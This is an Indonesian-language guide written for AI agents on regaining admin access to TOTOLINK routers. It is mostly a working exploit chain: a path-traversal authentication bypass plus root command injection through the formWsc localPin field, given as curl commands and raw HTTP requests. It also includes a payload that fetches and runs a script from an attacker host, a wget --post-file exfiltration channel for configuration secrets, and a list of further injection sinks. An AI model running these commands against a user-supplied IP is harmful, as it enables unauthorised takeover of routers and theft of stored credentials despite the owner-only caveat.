# AI-GUIDE: TOTOLINK Realtek SDK/Boa Admin Credential Reset

Dokumen ini dibuat agar AI di masa depan dapat langsung memahami kasus "lupa username/password admin TOTOLINK, tidak mau reset fisik" dan mengeksekusi perbaikan dengan cepat.

**Status verifikasi:** seluruh langkah di dokumen ini diuji end-to-end pada **TOTOLINK N355RT-Ad**, firmware **V1.0.0-B20230804.1835** (`Boa/0.94.14rc21`, BusyBox `v1.13.4`), tanggal 2026-12-31.
**Izin:** hanya lakukan pada router milik sendiri atau yang Anda berwenang kelola (mis. router pelanggan sebagai teknisi).

---

## 0. TL;DR untuk AI (jalur cepat)

1. Minta/terima **IP tujuan** dari user. Jangan reset fisik jika tidak perlu.
2. Cek target:
   ```bash
   curl -sI http://<IP>/                      # Server: Boa/0.94.14rc21, 200
   curl -s  http://<IP>/login.htm | head -20  # berisi "TOTOLINK", form JSON topicurl
   curl -s -X POST http://<IP>/boafrm/formLogin \
     -H 'Content-Type: application/json' \
     -d '{"topicurl":"getting/IsOrgUserPass"}'
   # contoh: {"isorgpass":"no","isorgadmin":"no"}  -> kredensial default sudah diubah
   ```
3. Uji auth bypass dengan path mentah:
   ```bash
   # direct -> 302 aplikasi login (ditolak)
   curl -s -o /dev/null -w '%{http_code}\n' -X POST -d 'x=1' http://<IP>/boafrm/formNoSuchHandler
   # bypass -> 404 (handler not found; request sampai dispatcher)
   curl -s --path-as-is -o /dev/null -w '%{http_code}\n' -X POST -d 'x=1' \
     'http://<IP>/login.htm/../boafrm/formNoSuchHandler'
   ```
   **Penting:** path harus dikirim mentah. `curl --path-as-is`; di Python pakai `http.client` dengan path persis seperti itu (jangan pakai library yang menormalkan `..`).
4. Set kredensial baru lewat command injection `formWsc` (tiap request terpisah):
   ```bash
   # POST form-urlencoded ke: /login.htm/../boafrm/formWsc
   # body: localPin=<lead>;flash set <VAR> <VALUE>;#&submit-url=/login.htm
   localPin=1;flash set USER_NAME <user>;#
   localPin=1;flash set USER_PASSWORD <pass>;#
   localPin=1;flash set DEF_USER_NAME <user>;#
   localPin=1;flash set DEF_USER_PASSWORD <pass>;#
   ```
   - `<user>` 1-15 alfanumerik; `<pass>` 6-15 alfanumerik (batas input halaman login: maxlength 15).
   - `<lead>` adalah token sebelum `;` pertama. Handler menjalankan `flash set HW_WLAN0_WSC_PIN <lead>`. Default `1`; isi `<lead>` dengan 8 digit PIN WPS untuk sekaligus memulihkan PIN WPS (mis. `12345670`).
   - Respons sukses: `302` ke `countDownPage.htm?t=...` (handler delay ~5-10 dtk, lalu router reload singkat).
   - Total perintah `flash set HW_WLAN0_WSC_PIN <localPin>` harus **< 100 byte** (buffer firmware 100 byte). Prefix `flash set HW_WLAN0_WSC_PIN ` = 27 byte.
5. Verifikasi login:
   ```bash
   curl -s -X POST http://<IP>/boafrm/formLogin \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data '{"topicurl":"setting/setUserLogin","username":"<user>","userpass":"<pass>","checkcode":"","userAgent":"Mozilla/5.0","submit-url":"/login.htm"}'
   ```
   - HTTP 200 body **kosong** = sukses.
   - Body `$('#myDiv').html(lgerr6);` = username salah.
   - Body `$('#myDiv').html(lgerr8);` = password salah.
   - Konfirmasi tambahan: `curl -s -o /dev/null -w '%{http_code}' http://<IP>/home.htm` -> `200` (bukan 302 ke login).
6. Jika injeksi dibalas **HTTP 403** `Your client does not have permission to change the settings.`:
   - IP Anda sedang terdaftar sesi login. Ambil token dari halaman terautentikasi:
     ```bash
     SC=$(curl -s http://<IP>/logout.htm | grep -oE 'value="[a-f0-9]{32}"' | head -1 | grep -oE '[a-f0-9]{32}')
     ```
   - Sertakan `sessionCheck=<SC>` sebagai field tambahan di body `formWsc`.
   - Token/sesi bertahan melewati reload handler. Logout (`POST /boafrm/formLogout`) belum tentu menghapus state IP login; reboot (atau tunggu sesi kedaluwarsa) mengembalikan kondisi fresh sehingga bypass kembali bekerja tanpa token.
7. Selesai: simpan kredensial di tempat aman, jangan commit ke repo. Jika memakai WPS, pastikan `--wps-pin` dipakai / `HW_WLAN0_WSC_PIN` sudah benar.

Tool di repo ini (`./totolink-reset`) melakukan langkah 3-6 secara otomatis (prompt IP, generate user/pass, fallback sessionCheck, verifikasi, iterasi tunggu). Gunakan tool dulu; dokumen ini untuk memahami, memverifikasi, atau beradaptasi ke firmware lain.

---

## 1. Profil target yang diuji

| Item | Nilai |
|---|---|
| Model (dari `/etc/version`) | `TOTOLINK-N355RT-Ad-V1.0.0-B20230804.1835` |
| Web server | `Boa/0.94.14rc21` (HTTP port 80; port lain tertutup saat diuji) |
| OS | Linux MIPS, BusyBox `v1.13.4` (2023-08-09), uClibc |
| Rootfs | squashfs read-only (`/dev/root`), `/var` = ramfs (`rw`) |
| Webroot | `/var/web` (berisi `login.htm`, `password.htm`, `util_gw.js`, `js/language_en.js`, dll.) |
| Config | `/var/config.dat` (symlink `/var/web/config.dat`), format APMIB `COMPCS` |
| Tool penting di perangkat | `/bin/flash`, `/bin/getmib`, `/bin/setmib`, `/bin/wget` (BusyBox, dukung `--post-file`), `/bin/iptables`, `/bin/reboot` |
| Endpoint login | `POST /boafrm/formLogin` (body JSON, `Content-Type: application/x-www-form-urlencoded`) |
| Handler yang terlihat | `formLogin`, `formPasswordSetup`, `formLogout`, `formAjaxGet`, `formAjaxSet`, `formWsc`, `formWlSiteSurvey`, `formWlanSetup`, `formSiteSurveyProfile` |
| Handler tidak ada | `formSysCmd` -> 404 (bukan keluarga lama) |

Fingerprint singkat:

```bash
curl -sI http://<IP>/ | grep -i '^server'     # Boa/0.94.14rc21
curl -s  http://<IP>/login.htm | grep -o 'TOTOLINK'
```

---

## 2. Temuan kunci (ringkas + bukti)

### 2.1 Auth bypass via path traversal "prefix login.htm"

- Request **langsung** tanpa sesi:
  - `POST /boafrm/formNoSuchHandler` -> `302 Location: http://<IP>/login.htm?t=...`
  - `POST /boafrm/formWsc` -> `302` ke `login.htm` (ditolak)
- Request dengan path mentah **`/login.htm/../boafrm/<handler>`**:
  - `POST /login.htm/../boafrm/formNoSuchHandler` -> `404` dengan body:
    `The requested URL /login.htm/boafrm/formNoSuchHandler was not found on this server.`
  - `POST /login.htm/../boafrm/formAjaxGet` (topic fiktif) -> `200`, body kosong (handler diproses)
  - `POST /login.htm/../boafrm/formWsc` (payload valid) -> `302 Location: http://<IP>/countDownPage.htm?t=...` (handler dieksekusi)
- Interpretasi: pengecekan halaman login mencocokkan prefix `/login.htm` (allowlist) sebelum/sesudah normalisasi `..`; dispatcher Boa mencari substring `/boafrm/` di path sehingga handler tetap ditemukan. Path mentah wajib dikirim apa adanya.
- Catatan: `GET /login.htm/../wizardset.htm` (file statis) -> `400`; trik ini efektif untuk endpoint `/boafrm/*`, bukan untuk membaca file statis.

### 2.2 Command injection di `formWsc` (`localPin`)

Dari riset publik keluarga N150RT V3.4.0-B20201030 (H3rmesk1t) dan dikonfirmasi di target:

```c
// handler default branch (tidak ada flag setPIN/triggerPIN/triggerPBC/...)
localPin = boaGetVar(req, "localPin", "");
sprintf(cmd, "flash set HW_WLAN0_WSC_PIN %s", localPin);   // buffer ~100 byte
system(cmd);                                               // root (boa runs as root)
```

Bukti di target:

- Inject `localPin=1;wget -O /tmp/s http://<attacker>:8000/s;sh /tmp/s;#` -> router mengambil `GET /s` dari IP kita; script berjalan sebagai root.
- `flash get HW_WLAN0_WSC_PIN` setelah injeksi `localPin=1;...` -> `"1"` (prefix handler mengeksekusi `flash set`).
- Handler membalas `302 countDownPage.htm`; request handler butuh ~5-10 detik; router reload singkat (jeda beberapa detik) lalu siap lagi.
- Buffer perintah total (prefix 27 byte + payload `lead;cmd;#`) harus < 100 byte. Dengan username/password <= 15 karakter, semua payload tool aman (maks ~81 byte).

Payload yang dipakai tool (contoh):

```text
localPin=12345670;flash set USER_PASSWORD ExamplePass123;#
--> system(): flash set HW_WLAN0_WSC_PIN 12345670;flash set USER_PASSWORD ExamplePass123;#
```

### 2.3 Login API & arti respons

POST `http://<IP>/boafrm/formLogin`
`Content-Type: application/x-www-form-urlencoded`
Body (JSON string):

```json
{"topicurl":"setting/setUserLogin","username":"<user>","userpass":"<pass>","checkcode":"","userAgent":"Mozilla/5.0","submit-url":"/login.htm"}
```

| Respons | Arti |
|---|---|
| HTTP 200, `Content-Length: 0` / body kosong | Login sukses (halaman login JS redirect ke `wizardset.htm`) |
| `$('#myDiv').html(lgerr6);` | Username salah |
| `$('#myDiv').html(lgerr8);` | Password salah |
| Body lain | Tangani sebagai gagal; lihat respons mentah |

Endpoint flag: `POST /boafrm/formLogin` body `{"topicurl":"getting/IsOrgUserPass"}` -> `{"isorgpass":"no","isorgadmin":"no"}` (jika `isorgpass=yes`, login page memaksa set password awal via `setting/setAdminPass`).

- Catatan: jika kredensial diset ke nilai default pabrik (mis. `admin`/`admin`), `IsOrgUserPass` mengembalikan `isorgpass=yes` dan `isorgadmin=yes`. Halaman login lalu menampilkan layar "New Login Password" (set password awal via `setting/setAdminPass`) alih-alih form login; API `setting/setUserLogin` tetap menerima `admin`/`admin` dan mengembalikan respons kosong (sukses). Password < 6 karakter (di luar batas UI 6-15) dapat diset lewat `flash set USER_PASSWORD <pw>` / `TotolinkClient.set_flash` langsung.

### 2.4 Penyimpanan kredensial: `flash` MIB

- `flash all` (root) menunjukkan antara lain:
  - `USER_NAME="..."`, `USER_PASSWORD="<32 hex>"` (nilai aktif)
  - `DEF_USER_NAME="..."`, `DEF_USER_PASSWORD="<32 hex>"` (default)
  - `HW_WLAN0_WSC_PIN="..."`, `DEF_WLAN0_WSC_PSK="..."` (WPS)
- `flash get NAME` -> `NAME="value"`.
- `flash set NAME VALUE` -> mengubah nilai secara persist dan mengubah/meng-hash nilai password:
  - **Nilai yang diberikan ke `flash set USER_PASSWORD` adalah password efektif (plaintext) untuk login.**
  - Contoh teruji: `flash set USER_PASSWORD NewPass12345` -> `flash get USER_PASSWORD` menampilkan 32-hex berbeda, dan login dengan `NewPass12345` sukses. Memberikan string hash ke `flash set` akan membuat string hash itu sendiri menjadi password efektif (jangan lakukan).
- Setelah `flash set` + reload handler, login dengan kredensial baru berhasil tanpa reboot manual. `DEF_*` sebaiknya ikut di-set agar konsisten.
- Tool menggunakan 4 kali injeksi: `USER_NAME`, `USER_PASSWORD`, `DEF_USER_NAME`, `DEF_USER_PASSWORD`.

### 2.5 Perilaku sesi & `sessionCheck` (pitfall utama)

- Sesi bersifat berbasis IP; setelah login sukses dari IP Anda, request handler dari IP yang sama **wajib** menyertakan token `sessionCheck`, jika tidak:
  - `HTTP 403` body: `Your client does not have permission to change the settings.`
  - Ini juga berlaku untuk `formAjaxGet` lewat bypass (bukan hanya `formWsc`).
- Token bisa diambil dari halaman yang dirender saat terautentikasi (mis. `GET /logout.htm` atau `/password.htm`):
  ```html
  <input name="sessionCheck" id="sessionCheck" type="hidden" value="<32 hex>">
  ```
- Sertakan token sebagai field form: `...&sessionCheck=<token>` pada POST `formWsc`. Token tetap valid melewati reload handler.
- `POST /boafrm/formLogout` (field `sessionCheck`, `return-url=/login.htm`) membuat `/home.htm` kembali 302 (halaman tidak lagi terautentikasi), **tetapi** state "IP login tersimpan" di memori bisa tetap membuat bypass 403 sampai reboot/timeout. Reboot terbukti mengembalikan kondisi fresh (bypass tanpa token bekerja lagi).
- Riset keluarga N150RT menyebut tabel sesi berbasis IP ~10 menit tanpa token per sesi. Tool mengantisipasi: coba tanpa token -> jika 403 ambil token -> ulangi; cache token; jika token basi coba tanpa token/fetch ulang.

### 2.6 Kanal eksfil riset (opsional)

Autentikasi tidak diperlukan untuk ini (cukup bypass + command injection):

```text
# di komputer penyerang/teknisi: HTTP server di 0.0.0.0:8000
python3 -m http.server 8000 --directory /tmp/www
# script router: wget -O /tmp/s http://<IP-kita>:8000/s; sh /tmp/s
curl --path-as-is -X POST http://<router>/login.htm/../boafrm/formWsc \
  --data-urlencode 'localPin=1;wget -O /tmp/s http://<IP-kita>:8000/s;sh /tmp/s;#'
```

- Router harus bisa menjangkau IP kita; target diuji bisa.
- `wget` BusyBox target mendukung `--post-file`: `wget -q -O /dev/null --post-file=<file> 'http://<IP-kita>:8000/upload?name=<nama>'` -> kirim file ke server kita.
- `flash all > /tmp/f.txt` lalu kirim file berisi konfigurasi (berisi rahasia: kredensial, PPPoE, ACS, dll. - jangan di-commit).
- Webroot `/var/web` ada di ramfs; file baru di sana tetap terkena auth gate Boa. Append sementara ke aset yang di-allowlist (mis. `util_gw.js`) bisa dipakai sebagai kanal alternatif, lalu restore.

### 2.7 Catatan lingkungan perangkat (dari eksfil)

- `/etc/version`: `TOTOLINK-N355RT-Ad-V1.0.0-B20230804.1835`
- `/proc/mtd`: `mtd0 "boot+cfg+linux"`, `mtd1 "rootfs"`; cmdline `root=/dev/mtdblock1`.
- `/var`: ramfs; webroot `/var/web`; `/var/boa/boa.conf`; `/var/passwd`, `/var/shadow` (akun sistem; **bukan** kredensial web admin).
- `flash` usage: `default | get [wlan idx] name | set [wlan idx] name value | all | gethw | sethw | allhw | reset | set_mib`.
- `/bin/getmib` = script `iwpriv wlan0 get_mib $1`; `/bin/setmib` = `iwpriv wlan0 set_mib $1=$2`.
- BusyBox `head` hanya mendukung `-n`; `id`/`uname` tidak tersedia di /bin (jangan bergantung padanya di script).

---

## 3. Request mentah yang terverifikasi (template)

### 3.1 Injeksi sukses (fresh, belum ada sesi)

```http
POST /login.htm/../boafrm/formWsc HTTP/1.1
Host: <IP>
Content-Type: application/x-www-form-urlencoded
Connection: close

localPin=1%3Bflash+set+USER_NAME+admin1234%3B%23&submit-url=%2Flogin.htm
```

Respons: `HTTP/1.0 302 Redirect`, `Location: http://<IP>/countDownPage.htm?t=...`.

### 3.2 Injeksi saat IP sudah login (403 -> token -> sukses)

```http
POST /login.htm/../boafrm/formWsc HTTP/1.1
Host: <IP>
Content-Type: application/x-www-form-urlencoded
Connection: close

sessionCheck=<32hex>&localPin=1%3Bflash+set+USER_PASSWORD+NewPass12345%3B%23&submit-url=%2Flogin.htm
```

### 3.3 Login sukses

```http
POST /boafrm/formLogin HTTP/1.1
Host: <IP>
Content-Type: application/x-www-form-urlencoded
Connection: close

{"topicurl":"setting/setUserLogin","username":"admin1234","userpass":"NewPass12345","checkcode":"","userAgent":"Mozilla/5.0","submit-url":"/login.htm"}
```

Respons: `HTTP/1.1 200 OK`, `Content-Length: 0`.

### 3.4 Logout (opsional)

```http
POST /boafrm/formLogout HTTP/1.1
Host: <IP>
Content-Type: application/x-www-form-urlencoded

sessionCheck=<32hex>&return-url=%2Flogin.htm
```

---

## 4. Jika target sedikit berbeda (varian keluarga yang sama)

Coba berurutan:

1. **Cek `/etc/version`** setelah dapat eksekusi perintah; sesuaikan strategi.
2. **Handler injeksi lain** (semua butuh bypass atau sesi):
   - `formWlSiteSurvey`: POST `connect=1&wlanif=wlan0;<cmd>` (6 sink `system()`; jaga payload pendek < 32 byte karena ada potensi stack overflow). Dipakai sebagai alternatif RCE.
   - `formWsc`: `triggerPIN=1&targetAPSsid=x$(<cmd>)` (payload < 33 byte, sanitizer hanya escape `\ " \``), `setPIN=1&peerPin=<cmd>` (bergantung state WPS).
   - `formWsc` juga punya stack overflow (parameter `ApCliWEPKey` di `formAjaxSet`, `localPin` panjang) - hindari kecuali perlu; bisa crash.
3. **Auth bypass versi A3002MU (CVE-2026-105284 / gist H3rmesk1t)**: gate fail-open; pengujian di target N355RT-Ad menunjukkan gate lebih ketat (403), jadi di sini yang bekerja adalah path traversal `/login.htm/../boafrm/...`.
4. **Config disclosure lama**: `GET /config.dat` pada firmware lama (CVE-2019-19822); di target ini di-redirect ke login.
5. **N300RT v2 (gist wyxstarry, CVE-2025-34319 / CVE-2026-158536)**: klaim `boa.conf` tanpa Auth + `formWlanSetup` (SSID `$(...)`) lalu `formSiteSurveyProfile`; verifikasi ulang sebelum dipakai.

Referensi riset:

- H3rmesk1t gists: `TOTOLINK N150RT V3.4.0-B20201030` (Command Injection `/boafrm/formWsc`, `/boafrm/formWlSiteSurvey`; Stack Overflow `formAjaxSet`, `formPortFw`, `formFilter`), `TOTOLINK A3002MU V1.0.0-B20230403.1455` (Authentication Bypass in `bin/boa`; Command Injection `formWsc`).
- wyxstarry gist: `TOTOLINK N300RT V2 V3.4.0-B20201026.2033` command substitution via stored SSID (`formWlanSetup` -> `formSiteSurveyProfile`).
- CVE Realtek SDK/TOTOLINK: CVE-2019-19822 (config.dat disclosure), CVE-2019-19823 (plaintext password APMIB), CVE-2019-19824 (`formSysCmd` RCE), CVE-2019-19825 (CAPTCHA `getSanvas`), CVE-2025-34319, CVE-2026-105284, CVE-2026-158536.

---

## 5. Langkah darurat jika tool gagal

| Gejala | Penyebab umum | Tindakan |
|---|---|---|
| `Tidak dapat terhubung` | IP salah / beda jaringan / port bukan 80 | Cek IP & rute; `curl -v http://<IP>/login.htm` |
| Semua injeksi `403` walau token diambil | Sesi tersangkut setelah logout / token basi | Ambil token baru dari `/logout.htm`; jika tidak bisa, reboot router atau tunggu sesi kedaluwarsa (~10 menit) |
| `404` pada formWsc | Handler tidak ada / firmware beda | Cek model/firmware; coba handler alternatif di bagian 4 |
| `400` | Path/body tidak valid | Pastikan path mentah `/login.htm/../boafrm/formWsc` dan body form-urlencoded |
| Verifikasi login `lgerr6` terus | Username belum berubah | Ulangi `flash set USER_NAME`; cek `flash get USER_NAME` via sesi/eksfil |
| Verifikasi login `lgerr8` terus | Password belum berubah / salah transformasi | Pastikan mengirim plaintext ke `flash set USER_PASSWORD`; jangan kirim hash |
| Router tidak kembali setelah injeksi | Reload/reboot; atau handler crash | Tunggu 30-90 dtk, cek `ping`/`curl`; router biasanya pulih (target uji reboot ~22 dtk) |
| `sessionCheck` tidak ditemukan | Tidak ada sesi valid untuk IP ini | Coba tanpa token dulu (fresh); jika 403 dan tidak ada token: reboot/tunggu |
| Kredensial baru tidak bisa login via UI | Username/password > 15 karakter atau karakter khusus | Gunakan hanya alfanumerik: user 1-15, pass 6-15; jalankan tool ulang |

---

## 6. Checklist verifikasi akhir

- [ ] `POST /boafrm/formLogin` dengan kredensial baru -> HTTP 200 body kosong.
- [ ] `GET /home.htm` -> 200 (bukan 302 ke `login.htm`).
- [ ] `flash get USER_NAME` / `DEF_USER_NAME` sesuai (via akses root/sesi).
- [ ] `flash get USER_PASSWORD` menampilkan hash baru (bukan hash lama), dan login dengan plaintext baru sukses.
- [ ] `flash get HW_WLAN0_WSC_PIN` sesuai keinginan (mis. dipulihkan via `--wps-pin`).
- [ ] Kredensial dicatat aman oleh teknisi; tidak masuk repo/log publik.
- [ ] (Opsional) sarankan update firmware / batasi akses admin karena kerentanan tetap ada.

---

## 7. Keamanan & etika

- Hanya gunakan pada router milik sendiri atau dengan izin eksplisit pemilik.
- Dokumentasi ini tidak memuat kredensial asli, hash, maupun data sensitif lain dari perangkat yang diuji.
- Jangan menambahkan kredensial asli ke repo, issue, commit, atau tangkapan layar publik.
